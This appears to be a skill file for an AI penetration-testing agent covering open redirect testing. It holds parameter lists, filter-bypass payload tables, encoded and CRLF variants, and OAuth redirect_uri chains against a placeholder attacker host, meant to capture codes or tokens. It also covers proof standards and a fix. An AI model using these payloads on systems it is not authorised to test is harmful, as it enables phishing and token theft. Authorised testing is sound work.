---
name: open-redirect
description: "Open redirect vulnerability testing. Use when checking URL redirect parameters for open-redirect or SSRF chaining."
metadata:
  user-invocable: "true"
---

# Open Redirect

## Start here

Use when a page sends the browser on to an address that a user can influence: after login, logout, sign-up, payment,
language change, "you are leaving this site", links in mails, short links.

Find it
1. Parameters: next, url, continue, return, return_to, returnTo, return_url, redirect, redirect_to, redirectTo, redirect_uri,
   callback, callbackUrl, dest, destination, goto, target, rurl, service, RelayState, state, checkout_url. Also in the path
   (/redirect/https://...), in a cookie, and the Referer header. Add one that isn't there to the login page: ?next=/q7x
2. Send the normal value, then your host. Look at the answer itself: curl -si "URL" and read Location:. A page that
   redirects by script or <meta> has no such header: search the scripts for location=, location.href, location.replace,
   router.push, window.open.
   osm proves it: load "proofs", prove_injection kind redirect, with {{osm}} in place of the address.
3. Refused? Find out what is checked, then take the fitting one (EVIL is a host of yours):
   must start with /        //EVIL     /\EVIL     /%09/EVIL     ///EVIL     \/EVIL
   must not hold http://    //EVIL     https:EVIL (leaves only if the page is http, and the other way round)
   must hold the name       https://EVIL/TARGET     https://EVIL?TARGET     https://EVIL#TARGET
   must start with it       https://TARGET.EVIL     https://TARGET@EVIL
   must end with it         https://EVILTARGET     https://EVIL/.TARGET
   two parsers              https://EVIL\@TARGET (browsers go to EVIL, many libraries read TARGET)
   decoded twice            %252F%252FEVIL
   any subdomain allowed    one you can take (subdomain-takeover), or an open redirect there
4. Log in or finish the step for real: some pages check the value only when they show the form.
5. A script sets the address? Try javascript:alert(1): that is xss and worth far more. In a Location header it never runs.

What it is worth: alone mostly refused or low. Look for the chain first
- OAuth: redirect_uri on this host + this redirect: the code or token goes on to you. What stands after # (an access token)
  travels along when the new address has no # of its own. Playbook oauth.
- ssrf: the allowlist trusts this host, and the server follows redirects.
- client-side-path-traversal: fetch follows the redirect to your JSON.
- A password or session token in the address, passed on with the redirect.

Proof
- The Location header with your host, or the address where the browser really ends, started from a link that a victim can
  click. Use example.com or a host of yours, no copied login page.
- For a chain: the token of your second account at your host.

Do not report
- A redirect to another page of the same site, or to a fixed partner.
- One that needs a header only the sender can set (Host, X-Forwarded-Host): see host-header for what may come of it.
- A page that asks "you are leaving, continue?" and shows the address.

## Reference

### How browsers read them (checked with the URL parser on a page of https://TARGET/)

```
//EVIL   ///EVIL   ////EVIL   /\EVIL   \/EVIL   /<tab>/EVIL       go to EVIL
http:EVIL                                                          goes to EVIL (other scheme than the page)
https:EVIL   https:/EVIL                                           stay on TARGET (same scheme)
https://EVIL\@TARGET                                               goes to EVIL
https://TARGET@EVIL                                                goes to EVIL
https;/EVIL                                                        stays on TARGET
```

### Encoded, when the value is decoded once more on the way

```
https%3A%2F%2FEVIL      %2F%2FEVIL      %2F%5CEVIL      %68%74%74%70%73%3a%2f%2fEVIL
/%0d%0aLocation:%20https://EVIL         a line break in the header: crlf-injection
/redirect?url=/redirect?url=https://EVIL         through its own redirect page
```

### Where frameworks put it

- next: Django, Flask-Login. callbackUrl: NextAuth. redirectTo: Remix, SvelteKit. ReturnUrl: ASP.NET. RelayState: SAML.
  service: CAS. continue: Google style. In Angular, React and Vue the router may do it in the browser only.

### OAuth

```
/authorize?client_id=ID&response_type=code&redirect_uri=https://TARGET/redirect%3Furl%3Dhttps://EVIL
/authorize?client_id=ID&response_type=token&redirect_uri=https://TARGET/a/../redirect?url=https://EVIL
```

Exact comparison of redirect_uri stops both. `state` is no address by itself, but some apps keep the return page in it.

### Mobile

- An app that opens links of its own host in a web view, or hands on `intent:` addresses, can be led elsewhere: android, ios.

### Tools

- [OpenRedireX](https://github.com/devanshbatham/OpenRedireX); old addresses with parameters: gau or waybackurls, then
  grep -iE '[?&](next|url|return|redirect|continue|dest)[^=]*='.

### Fix to name in the report

- Accept only a path: parse it with the URL library against the own origin, and compare the origin of the result. Or a list of
  allowed targets, chosen by a short name.
